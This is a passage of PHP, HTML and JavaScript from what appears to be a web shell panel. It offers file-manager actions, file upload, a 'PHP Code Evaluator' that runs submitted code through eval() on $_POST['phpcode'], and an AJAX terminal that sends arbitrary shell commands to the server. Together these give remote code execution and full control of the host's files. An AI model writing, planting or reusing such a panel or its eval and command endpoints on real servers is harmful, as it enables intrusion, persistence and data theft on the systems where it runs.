          <input name="tool_hash_file" value="<?php echo hh(get_val($_POST, 'tool_hash_file', '')); ?>" placeholder="file path (leave empty to hash text)" style="width:100%; margin-bottom:4px;">
          <input name="tool_hash_text" value="<?php echo hh(get_val($_POST, 'tool_hash_text', '')); ?>" placeholder="text to hash" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm" name="tool_hash_run" value="1" style="width:100%;">Compute Hash</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--cyan); font-size:12px; margin-bottom:6px;"><i data-lucide="binary" class="icon"></i> Encode / Decode</div>
        <form method="post"><?php echo csrf_field(); ?>
          <select name="tool_transform_operation" style="width:100%; margin-bottom:4px;">
            <?php foreach (array('base64_encode', 'base64_decode', 'url_encode', 'url_decode', 'hex_encode', 'hex_decode', 'html_entities', 'json_pretty', 'json_minify') as $operation) { ?><option value="<?php echo $operation; ?>"<?php echo get_val($_POST, 'tool_transform_operation', 'base64_encode') === $operation ? ' selected' : ''; ?>><?php echo $operation; ?></option><?php } ?>
          </select>
          <input name="tool_transform_text" value="<?php echo hh(get_val($_POST, 'tool_transform_text', '')); ?>" required placeholder="text to convert" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-cyan" name="tool_transform_run" value="1" style="width:100%;">Transform</button>
        </form>
      </div>
    </div>

    <?php foreach ($toolResults as $toolResult) { ?>
      <div style="margin-top:12px; padding:10px; background:var(--bg); border:1px solid <?php echo $toolResult['ok'] ? 'var(--green)' : 'var(--red)'; ?>; border-radius:6px;">
        <b style="color:<?php echo $toolResult['ok'] ? 'var(--green)' : 'var(--red)'; ?>; font-family:'JetBrains Mono',monospace; font-size:12px;"><i data-lucide="<?php echo $toolResult['ok'] ? 'check-circle' : 'alert-triangle'; ?>" class="icon"></i> <?php echo hh($toolResult['title']); ?></b>
        <pre style="margin-top:8px; max-height:320px; overflow:auto; white-space:pre-wrap; word-break:break-all; font-family:'JetBrains Mono',monospace; font-size:11px; color:var(--text);"><?php echo hh($toolResult['text']); ?></pre>
      </div>
    <?php } ?>
  </details>
</div>


<!-- PHP Eval Card -->
<div class="card">
  <div class="card-header">
    <div class="card-title" style="color:var(--yellow);">
      <i data-lucide="code-2" class="icon" style="color:var(--yellow);"></i>
      PHP Code Evaluator
    </div>
  </div>
  <form method="post" style="margin:0;"><?php echo csrf_field(); ?>
    <textarea name="phpcode" required style="width:100%; height:90px; padding:8px 12px; font-size:12px;" placeholder="// Enter PHP code (e.g. echo phpversion(); or print_r($_SERVER);)"><?php echo hh(get_val($_POST, 'phpcode', '')); ?></textarea>
    <div style="margin-top:8px; display:flex; justify-content:flex-end;">
      <button type="submit" class="btn btn-amber"><i data-lucide="terminal" class="icon"></i> Evaluate</button>
    </div>
  </form>
  <?php
  if (isset($_POST['phpcode']) && $_POST['phpcode'] !== '') {
      echo '<div style="margin-top:10px;"><pre class="term-window" style="color:#fde047;">';
      ob_start();
      try { eval($_POST['phpcode']); }
      catch (Throwable $error) { echo "\n" . get_class($error) . ': ' . $error->getMessage(); }
      $r = ob_get_clean();
      echo hh($r === '' ? '[Evaluation completed with no output.]' : $r);
      echo '</pre></div>';
  }
  ?>
</div>

<script>
// -------- REAL INTERACTIVE TERMINAL JAVASCRIPT (AJAX + HISTORY + HOTKEYS) --------
var termCwd = <?php echo json_encode($cwd, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_INVALID_UTF8_SUBSTITUTE); ?>;
var termUser = <?php echo json_encode($user, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_INVALID_UTF8_SUBSTITUTE); ?>;
var termHost = <?php echo json_encode($host, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_INVALID_UTF8_SUBSTITUTE); ?>;
var csrfToken = <?php echo json_encode($csrfToken); ?>;
var pendingCommand = null;
var isWin = <?php echo $isWinOS ? 'true' : 'false'; ?>;
var cmdHistory = [];
var historyIndex = -1;

var termInput = document.getElementById('termInput');
var termBody = document.getElementById('termBody');
var termHistory = document.getElementById('termHistory');
var promptPath = document.getElementById('promptPath');
var promptSym = document.getElementById('promptSym');

function fileAction(element, action) {
    var path = element.getAttribute('data-path');
    var name = element.getAttribute('data-name');
    var forms = {rename:'rn', chmod:'cm', copy:'cpf', move:'mvf', zip:'zpf', delete:'deleteForm'};
    var form = document.getElementById(forms[action]);
    var value;
    if (action === 'delete' || action === 'zip') {
        if (!confirm((action === 'delete' ? 'Move to Recycle Bin: ' : 'Zip directory ') + name + '?' + (action === 'delete' ? ' Restore is available from the Recycle Bin.' : ''))) return false;
        form.elements[action === 'delete' ? 'delete_path' : 'zip_path'].value = path;
    } else {
        value = prompt(action === 'rename' ? 'New name:' : action === 'chmod' ? 'Chmod Octal (e.g. 0755, 0644):' : (action === 'copy' ? 'Copy' : 'Move') + ' destination path:', action === 'rename' ? name : action === 'chmod' ? element.getAttribute('data-mode') : path);
        if (value === null || value.trim() === '') return false;
        if (action === 'rename') {
            if (value === '.' || value === '..' || /[\\\/]/.test(value)) { alert('Enter a filename, not a path.'); return false; }
            if (value === name) return false;
            form.elements.rn_from.value = path;
            form.elements.rn_to.value = path.substring(0, Math.max(path.lastIndexOf('/'), path.lastIndexOf('\\')) + 1) + value;
        } else if (action === 'chmod') {
            if (!/^[0-7]{3,4}$/.test(value)) { alert('Enter a valid octal mode.'); return false; }
            form.elements.chmod_path.value = path;
            form.elements.chmod_val.value = value;
        } else {
            form.elements[action === 'copy' ? 'cp_from' : 'mv_from'].value = path;
            form.elements[action === 'copy' ? 'cp_to' : 'mv_to'].value = value;
        }
    }
    form.requestSubmit();
    return false;
}

function updateSelection() {
    var boxes = Array.from(document.querySelectorAll('.file-select')).filter(function(box) { return !box.closest('tr').hidden; });
    var selected = boxes.filter(function(box) { return box.checked; }).length;
    var all = document.getElementById('selectAll');
    all.checked = boxes.length > 0 && selected === boxes.length;
    all.indeterminate = selected > 0 && selected < boxes.length;
    all.disabled = boxes.length === 0;
    document.getElementById('selectionCount').textContent = selected + ' selected';
    document.getElementById('bulkDelete').disabled = selected === 0;
    var zip = document.getElementById('bulkZip');
    zip.disabled = selected === 0 || zip.getAttribute('data-available') !== '1';
}

function toggleSelection(checked) {
    document.querySelectorAll('.file-select').forEach(function(box) { box.checked = !box.closest('tr').hidden && checked; });
    updateSelection();
}

function confirmBulkAction(event) {
    var count = document.querySelectorAll('.file-select:checked').length;
    if (!count || !event.submitter) return false;
    return event.submitter.name === 'download_selected' || confirm('Move ' + count + ' selected items to Recycle Bin?');
}

function filterFiles() {
    var query = document.getElementById('fileFilter').value.trim().toLocaleLowerCase();
    var rows = Array.from(document.querySelectorAll('.file-row'));
    var visible = 0;
    rows.forEach(function(row) {
        row.hidden = row.getAttribute('data-filename').toLocaleLowerCase().indexOf(query) === -1;
        var box = row.querySelector('.file-select');
        if (row.hidden) box.checked = false;
        else visible++;
    });
    document.getElementById('filterEmpty').hidden = !query || visible > 0;
    document.getElementById('filterCount').textContent = visible + ' / ' + rows.length + ' items on this page';
    updateSelection();
}
document.getElementById('fileFilter').addEventListener('input', filterFiles);

var uploadForm = document.getElementById('uploadForm');
var uploadInput = uploadForm.querySelector('input[type=file]');
var uploadZone = document.getElementById('uploadZone');
var uploadStatus = document.getElementById('uploadStatus');
var uploadProgress = document.getElementById('uploadProgress');
var pendingUpload = null;
var dragDepth = 0;
function isFileDrag(event) { return event.dataTransfer && Array.from(event.dataTransfer.types).indexOf('Files') !== -1; }
window.addEventListener('dragover', function(event) { if (isFileDrag(event)) event.preventDefault(); });
window.addEventListener('drop', function(event) { if (isFileDrag(event)) event.preventDefault(); });
uploadZone.addEventListener('dragenter', function(event) {
    if (!isFileDrag(event)) return;
    event.preventDefault(); dragDepth++;
    uploadZone.style.borderColor = 'var(--cyan)';
});
uploadZone.addEventListener('dragleave', function(event) {
    if (!isFileDrag(event)) return;
    dragDepth = Math.max(0, dragDepth - 1);
    if (!dragDepth) uploadZone.style.borderColor = '';
});
uploadZone.addEventListener('drop', function(event) {
    if (!isFileDrag(event)) return;
    event.preventDefault(); dragDepth = 0; uploadZone.style.borderColor = '';
    if (pendingUpload) { uploadStatus.textContent = 'Wait for the current upload to finish.'; return; }
    var directories = Array.from(event.dataTransfer.items || []).some(function(item) { var entry = item.webkitGetAsEntry ? item.webkitGetAsEntry() : null; return entry && entry.isDirectory; });
    if (directories || !event.dataTransfer.files.length) { uploadStatus.textContent = 'Drop files only, not directories.'; return; }
    uploadInput.files = event.dataTransfer.files;
    document.getElementById('uploadTxt').textContent = uploadInput.files.length > 1 ? uploadInput.files.length + ' files selected' : uploadInput.files[0].name;
    uploadStatus.textContent = 'Files selected. Click Upload to send them.';
});
uploadForm.addEventListener('submit', function(event) {
    event.preventDefault();
    if (pendingUpload) return;
    if (!uploadInput.files.length) { uploadStatus.textContent = 'Choose or drop files before uploading.'; return; }
    var maxFiles = <?php echo (int)ini_get('max_file_uploads'); ?>;
    if (uploadInput.files.length > maxFiles) { uploadStatus.textContent = 'Select no more than ' + maxFiles + ' files per upload.'; return; }
    var fileLimit = <?php echo ini_bytes(ini_get('upload_max_filesize')); ?>;
    var postLimit = <?php echo ini_bytes(ini_get('post_max_size')); ?>;
    if (fileLimit > 0 && Array.from(uploadInput.files).some(function(file) { return file.size > fileLimit; })) { uploadStatus.textContent = 'A file exceeds the server per-file upload limit. Select smaller files.'; return; }
    var totalBytes = Array.from(uploadInput.files).reduce(function(total, file) { return total + file.size; }, 0);
    if (postLimit > 0 && totalBytes >= postLimit) { uploadStatus.textContent = 'Files exceed the total request limit. Upload fewer files at a time.'; return; }
    var data = new FormData(uploadForm);
    data.append('ajax_upload', '1');
    data.append('upload_count', String(uploadInput.files.length));
    var xhr = new XMLHttpRequest();
    var button = document.getElementById('uploadButton');
    pendingUpload = xhr; button.disabled = true; uploadInput.disabled = true;
    uploadProgress.hidden = false; uploadProgress.value = 0;
    uploadStatus.style.color = 'var(--text-muted)';
    uploadStatus.textContent = 'Sending files...';
    xhr.open('POST', window.location.href, true);
    xhr.setRequestHeader('X-File-Upload', '1');
    xhr.timeout = 120000;
    xhr.upload.onprogress = function(progress) {
        if (!progress.lengthComputable) { uploadProgress.removeAttribute('value'); return; }
        var percent = Math.round(progress.loaded / progress.total * 100);
        uploadProgress.value = percent;
        uploadStatus.textContent = percent < 100 ? 'Sending: ' + percent + '%' : 'Files sent; waiting for server processing...';
    };
    function finish(message, failed) {
        pendingUpload = null; button.disabled = false; uploadInput.disabled = false;
        uploadProgress.hidden = true;
        uploadStatus.style.color = failed ? 'var(--red)' : 'var(--green)';
        uploadStatus.textContent = message;
    }
    xhr.onload = function() {
        if (xhr.status === 413) { finish('Upload exceeds the server request limit. Select fewer or smaller files.', true); return; }
        var response;
        try { response = JSON.parse(xhr.responseText); }
        catch (error) { finish('Invalid server response. Refresh the listing before retrying; files may have been uploaded.', true); return; }
        var failed = xhr.status !== 200 || !response.ok;
        finish(response.error || response.message || 'Upload failed.', failed);
        if (!failed) { uploadInput.value = ''; window.location.reload(); }
        else if (response.message) uploadStatus.textContent += ' Refresh the listing before retrying partially uploaded files.';
    };
    xhr.onerror = function() { finish('Network error. Refresh the listing before retrying; files may have been uploaded.', true); };
    xhr.ontimeout = function() { finish('Upload request timed out. Server processing may continue; refresh before retrying.', true); };
    xhr.onabort = function() { finish('Stopped waiting. Refresh the listing before retrying.', true); };
    xhr.send(data);
});
window.addEventListener('beforeunload', function(event) { if (pendingUpload) { event.preventDefault(); event.returnValue = ''; } });

function closeTerminal() {
    document.getElementById('terminal-section').classList.remove('is-maximized');
    document.getElementById('terminal-section').style.display = 'none';
    document.getElementById('restoreTerminal').style.display = 'inline-flex';
}

function restoreTerminal() {
    document.getElementById('terminal-section').style.display = '';
    document.getElementById('restoreTerminal').style.display = 'none';
    termBody.style.display = '';
    document.querySelector('#terminal-section .quick-tags').style.display = '';
    focusTermInput();
}

function minimizeTerminal() {
    var hidden = termBody.style.display === 'none';
    termBody.style.display = hidden ? '' : 'none';
    document.querySelector('#terminal-section .quick-tags').style.display = hidden ? '' : 'none';
    document.getElementById('terminal-section').classList.remove('is-maximized');
}

function maximizeTerminal() {
    termBody.style.display = '';
    document.querySelector('#terminal-section .quick-tags').style.display = '';
    document.getElementById('terminal-section').classList.toggle('is-maximized');
}

function stopWaiting() {
    if (pendingCommand) pendingCommand.abort();
}

function focusTermInput() {
    if (termInput) {
        termInput.focus();
    }
}

function scrollToBottom() {
    if (termBody) {
        termBody.scrollTop = termBody.scrollHeight;
    }
}

function clearTerm() {
    if (termHistory) {
        termHistory.innerHTML = '';
    }
    if (termInput) {
        termInput.value = '';
        termInput.focus();
    }
}

function copyTerm() {
    var btn = document.getElementById('copyBtn');
    if (btn.disabled) return;
    var original = btn.innerHTML;
    btn.disabled = true;
    function status(text) {
        btn.textContent = text;
        setTimeout(function() { btn.innerHTML = original; btn.disabled = false; }, 2000);
    }
    if (!navigator.clipboard) { status('Copy needs HTTPS'); return; }
    navigator.clipboard.writeText(termHistory.innerText).then(function() {
        status('Copied!');
    }).catch(function() { status('Copy denied'); });
}

function appendToTerminal(cmd, output, commandCwd) {
    var entry = document.createElement('div');
    entry.className = 'term-history-entry';
    
    var sym = isWin ? '&gt;' : '$';
    var userPrompt = isWin ? '' : '<span class="term-prompt-user">' + escapeHtml(termUser) + '@' + escapeHtml(termHost) + '</span>:';
    
    var cmdLine = '<div class="term-line-cmd">' +
        userPrompt +
        '<span class="term-prompt-path">' + escapeHtml(commandCwd) + '</span>' +
        '<span class="term-prompt-sym">' + sym + '</span> ' +
        '<span>' + escapeHtml(cmd) + '</span>' +
    '</div>';
    
    var outBlock = '<div class="term-output-block">' + escapeHtml(output) + '</div>';
    entry.innerHTML = cmdLine + outBlock;
    termHistory.appendChild(entry);
    scrollToBottom();
}

function escapeHtml(text) {
    if (!text) return '';
    var div = document.createElement('div');
    div.innerText = text;
    return div.innerHTML;
}

function executeCommand(cmd) {
    cmd = cmd.trim();
    if (cmd === '' || pendingCommand) return;
    if (cmd.toLowerCase() === 'clear' || cmd.toLowerCase() === 'cls') {
        clearTerm(); cmdHistory.push(cmd); historyIndex = -1; return;
    }
    var commandCwd = termCwd;
    cmdHistory.push(cmd);
    historyIndex = -1;
    termInput.value = '';
    termInput.disabled = true;
    var stop = document.getElementById('stopCommand');
    stop.style.display = 'inline-flex';
    var xhr = new XMLHttpRequest();
    pendingCommand = xhr;
    xhr.open('POST', window.location.href, true);
    xhr.timeout = 35000;
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    function finish(output) {
        pendingCommand = null;
        termInput.disabled = false;
        stop.style.display = 'none';
        appendToTerminal(cmd, output, commandCwd);
        termInput.focus();
    }
    xhr.onload = function() {
        var response;
        try { response = JSON.parse(xhr.responseText); }
        catch (error) { finish('[Invalid server response. Refresh the page.]'); return; }
        if (xhr.status !== 200 || response.error) { finish('[Error: ' + (response.error || 'HTTP ' + xhr.status) + ']'); return; }
        if (response.cwd) { termCwd = response.cwd; promptPath.textContent = termCwd; }
        var output = response.output || '';
        if (response.exit_code !== null && response.exit_code !== undefined && response.exit_code !== 0) output += '\n[Exit code: ' + response.exit_code + ']';
        finish(output);
    };
    xhr.onerror = function() { finish('[Network request failed.]'); };
    xhr.ontimeout = function() { finish('[Request timed out after 35 seconds.]'); };
    xhr.onabort = function() { finish('[Stopped waiting. The command may continue until the server\'s 30-second limit.]'); };
    xhr.send('csrf=' + encodeURIComponent(csrfToken) + '&ajax_cmd=' + encodeURIComponent(cmd) + '&ajax_cwd=' + encodeURIComponent(commandCwd));
}

function execQuick(cmd) {
    if (termInput) {
        termInput.value = cmd;
        executeCommand(cmd);
    }
}

if (termInput) {
    termInput.addEventListener('keydown', function(e) {
        if (e.key === 'Enter') {
            e.preventDefault();
            executeCommand(termInput.value);
        } else if (e.key === 'ArrowUp') {
            e.preventDefault();
            if (cmdHistory.length > 0) {
                if (historyIndex === -1) {
                    historyIndex = cmdHistory.length - 1;
                } else if (historyIndex > 0) {
                    historyIndex--;
                }
                termInput.value = cmdHistory[historyIndex];
            }
        } else if (e.key === 'ArrowDown') {
            e.preventDefault();
            if (historyIndex !== -1) {
                if (historyIndex < cmdHistory.length - 1) {
                    historyIndex++;
                    termInput.value = cmdHistory[historyIndex];
                } else {
                    historyIndex = -1;
                    termInput.value = '';
                }
            }
        } else if (e.ctrlKey && e.key.toLowerCase() === 'l') {
            e.preventDefault();
            clearTerm();
        }
    });
}

// Auto-initialize Lucide Icons
if (window.lucide) lucide.createIcons();
filterFiles();
scrollToBottom();
</script>

</body>
</html>